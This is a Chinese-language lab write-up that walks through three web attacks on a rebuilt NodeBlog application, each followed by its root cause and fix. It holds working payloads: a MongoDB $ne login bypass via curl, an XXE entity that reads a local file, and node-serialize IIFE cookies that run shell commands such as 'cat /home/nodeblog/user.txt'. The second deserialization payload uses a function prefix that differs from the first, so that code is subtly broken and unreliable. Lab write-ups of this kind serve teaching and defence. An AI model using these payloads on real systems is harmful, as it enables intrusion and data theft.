# NodeBlog — 完整题解

<!-- TTP-WRITEUP:COMMON:BEGIN -->
## 环境与复现范围

NodeBlog 是一个基于 Express 与 MongoDB 的博客应用。靶机通过 TCP 5000 提供 Web 服务，所有 Challenge 阶段都从同一个公开站点开始。

本 Lab 将退役 HTB NodeBlog 的 Web 攻击路径拆分为三个可复用阶段：作者区域访问、文章导入处理、浏览器会话处理。当前 TryToPwn 版本是有明确范围的 Web-only 重建，不包含原机的 SSH 与 Linux Root 阶段；第三枚 Flag 对应 Web 进程运行账户。

访问地址为 `http://TARGET_IP:5000/`。将 `TARGET_IP` 替换为平台分配的靶机地址。无需额外配置 hosts。

原始应用源码没有公开。页面与业务流程根据公开 Writeup 重建；应用实际使用 Express、MongoDB、libxmljs2/libxml2 与上游 node-serialize 0.0.4。以下命令中的 Flag 值均省略，玩家应从目标业务中实际读取并提交。

## 资料来源

- [Hack The Box — NodeBlog](https://www.hackthebox.com/machines/nodeblog)
- [0xdf — HTB NodeBlog](https://0xdf.gitlab.io/2022/01/10/htb-nodeblog.html)
- [7Rocky — NodeBlog](https://7rocky.github.io/en/htb/nodeblog/)
- [Haxez — NodeBlog](https://haxez.org/nodeblog/)
- [GitHub Advisory — node-serialize](https://github.com/advisories/GHSA-q4v7-4rhw-9hqm)
<!-- TTP-WRITEUP:COMMON:END -->

<!-- TTP-WRITEUP:STAGE:BEGIN author-flag -->
## 第一阶段：进入作者区域并读取受限文章

### 目标与前置条件

从公开博客首页开始。访客可以浏览公开文章；作者登录后可以进入文章管理区域。本阶段的目标是取得作者区域访问能力，并读取其中受限的文章记录。

### 侦察与判断

先查看登录表单实际使用的字段名。NodeBlog 的登录接口同时接受常规表单和 JSON 请求。仅修改 Content-Type 而不改变请求体格式，会触发 JSON 解析错误；将请求体改为合法 JSON 后，才能继续判断后端如何处理字段类型。

应用将用户输入直接用于 MongoDB 查询。密码字段原本应是普通字符串，但 JSON 可以提交对象。测试时应观察应用是否强制要求密码为字符串，而不是只验证字段是否存在。

### 利用过程与 Flag 验证

向登录接口发送 JSON 请求，将 password 从普通字符串改为 MongoDB 查询操作符对象：

~~~bash
curl -i -c cookies.txt -b cookies.txt -X POST http://TARGET_IP:5000/login -H 'Content-Type: application/json' --data-raw '{"user":"admin","password":{"$ne":"wrong"}}'
~~~

成功后，响应会建立作者会话。使用保存的 Cookie 访问受限文章：

~~~bash
curl -sS -b cookies.txt http://TARGET_IP:5000/articles/staff-notes
~~~

在文章内容中读取第一枚 Flag。该 Flag 属于受限文章数据，不是额外的静态 Flag 接口。

### 原理与漏洞根因

MongoDB 的 `$ne` 表示“不等于”。当应用把客户端提交的对象直接作为查询条件时，password 不再是一个待比较的字符串，而成为一段 MongoDB 查询表达式。查询语义因此从“用户名和密码都精确匹配”变成“用户名匹配，且密码不等于指定值”。

关键问题是输入类型没有被约束。JSON 允许字符串、数字、数组和对象等不同类型；如果应用预期字符串，就必须在进入数据库查询前明确拒绝其他类型。

### 防护与修复

登录接口应验证 user 与 password 都是字符串，并使用专用密码哈希函数验证密码。不要把客户端对象直接合并进数据库查询条件；查询字段和操作符应由服务端代码固定生成。
<!-- TTP-WRITEUP:STAGE:END author-flag -->

<!-- TTP-WRITEUP:STAGE:BEGIN import-flag -->
## 第二阶段：检查文章导入流程

### 目标与前置条件

本阶段需要作者区域的有效会话。完成第一阶段后，作者界面会显示文章导入功能。本阶段要确认导入内容如何被解析，以及解析器是否会访问 XML 文档之外的资源。

### 侦察与判断

正常文章导入使用 XML 文档，根元素为 post，包含 title、description 与 markdown 三个字段。上传合法 XML 后，应用会把解析结果填入文章编辑表单；此时还没有创建文章，作者仍需检查内容并保存。

需要特别关注 XML 文档类型声明（DOCTYPE）和外部实体（External Entity）的处理方式。如果解析器会展开外部实体，实体内容可能来自本地文件，而不只是 XML 文档中的文本。

### 利用过程与 Flag 验证

构造一个引用本地文件的外部实体，并将它放入 description 字段：

~~~xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE post [
  <!ENTITY xxe SYSTEM "file:///opt/blog/challenge-data/xxe-flag.txt">
]>
<post>
  <title>Import Review</title>
  <description>&xxe;</description>
  <markdown>Draft content</markdown>
</post>
~~~

将文件作为名为 file 的 multipart 字段上传：

~~~bash
curl -sS -b cookies.txt -F 'file=@post.xml;type=application/xml' http://TARGET_IP:5000/articles/xml
~~~

应用会把解析后的实体内容填入文章编辑表单。检查 description 字段，读取第二枚 Flag。这个过程验证的是文章导入解析器的行为，不需要把文章保存成公开文章。

### 原理与漏洞根因

NodeBlog 使用 libxmljs2 调用 libxml2 解析 XML，并启用了实体替换选项。解析器因此会解析并展开文档中的外部实体声明。攻击者控制的 XML 可以让解析器读取本地文件，再将读取结果带回正常的导入表单。

漏洞不在于上传 XML 本身，而在于解析器对外部实体的处理策略。上传内容即使不是可执行文件，也可能借由 XML 解析功能触发服务器端文件读取。

### 防护与修复

不需要外部实体时，应禁用 DTD 与外部实体解析，避免启用实体替换；优先使用安全默认值的 XML 解析器配置。若业务必须支持复杂 XML，应限制解析器可访问的协议与资源，并对导入文件设置大小、深度和实体展开限制。
<!-- TTP-WRITEUP:STAGE:END import-flag -->

<!-- TTP-WRITEUP:STAGE:BEGIN session-flag -->
## 第三阶段：审查浏览器会话处理

### 目标与前置条件

本阶段从已经取得的作者区域访问能力开始。应用会在浏览器中保存名为 auth 的 Cookie。目标是检查服务器如何读取和验证该 Cookie，并取得 Web 应用运行账户持有的第三枚 Flag。

### 侦察与判断

前一阶段的文件读取能力可以帮助检查应用入口代码。重点跟踪 auth Cookie 从 HTTP 请求进入服务器后的数据流，确认它是否仅被当作普通 JSON 数据解析，还是交给了能够恢复可执行对象的序列化库。

还要确认验证顺序：如果应用先对客户端提供的数据执行反序列化，再检查签名，那么签名验证并不能阻止反序列化阶段已经发生的副作用。

### 利用过程与 Flag 验证

NodeBlog 使用的 node-serialize 0.0.4 会识别带有特殊函数前缀的序列化值。下面先构造一个低影响命令，将当前进程身份写入临时文件：

~~~python
import json
import urllib.parse

payload = {
    "rce": "_$$ND_FUNC$$_function(){require('child_process').execSync('id > /tmp/nodeblog-rce-proof');}()"
}
print(urllib.parse.quote(json.dumps(payload, separators=(",", ":")), safe=""))
~~~

将输出保存为 COOKIE，并发送到首页：

~~~bash
COOKIE='<URL_ENCODED_JSON>'
curl -sS --cookie "auth=$COOKIE" http://TARGET_IP:5000/
~~~

这个 Cookie 用于触发反序列化副作用，不一定会通过后续签名验证，也不应把它当作已经建立的作者会话。读取临时文件时，继续使用第一阶段保存的有效作者会话 cookies.txt，通过文章导入功能读取 /tmp/nodeblog-rce-proof，确认命令以 nodeblog Web 进程身份执行。

确认执行上下文后，将命令改为读取 Web 账户的 Flag 文件并写入临时文件：

~~~python
payload = {
    "rce": "_$ND_FUNC$_function(){require('child_process').execSync('cat /home/nodeblog/user.txt > /tmp/nodeblog-flag03-proof');}()"
}
print(urllib.parse.quote(json.dumps(payload, separators=(",", ":")), safe=""))
~~~

把新生成的 Cookie 值发送到首页触发命令执行。随后仍使用第一阶段保存的有效作者会话，通过文章导入中的外部实体读取 /tmp/nodeblog-flag03-proof。读取到的内容即为第三枚 Flag。

### 原理与漏洞根因

应用把客户端可控的 auth Cookie 传入 node-serialize 的 unserialize 函数。该版本支持将特定格式的字符串恢复为函数，并在反序列化过程中执行立即调用函数表达式（IIFE）。

更关键的是，应用在反序列化之后才检查 Cookie 签名。即使后续签名验证失败，反序列化期间已经发生的命令执行也不会被撤销。因此，签名校验放在危险反序列化之后，无法形成有效的安全边界。

### 防护与修复

不要对客户端 Cookie 使用能够恢复函数或其他可执行对象的反序列化机制。若只需要传递简单会话数据，应使用 JSON.parse 等不支持可执行对象的格式，并在使用数据前验证签名与结构。更稳妥的方案是使用服务端会话存储，浏览器只持有不可预测的随机会话标识。
<!-- TTP-WRITEUP:STAGE:END session-flag -->
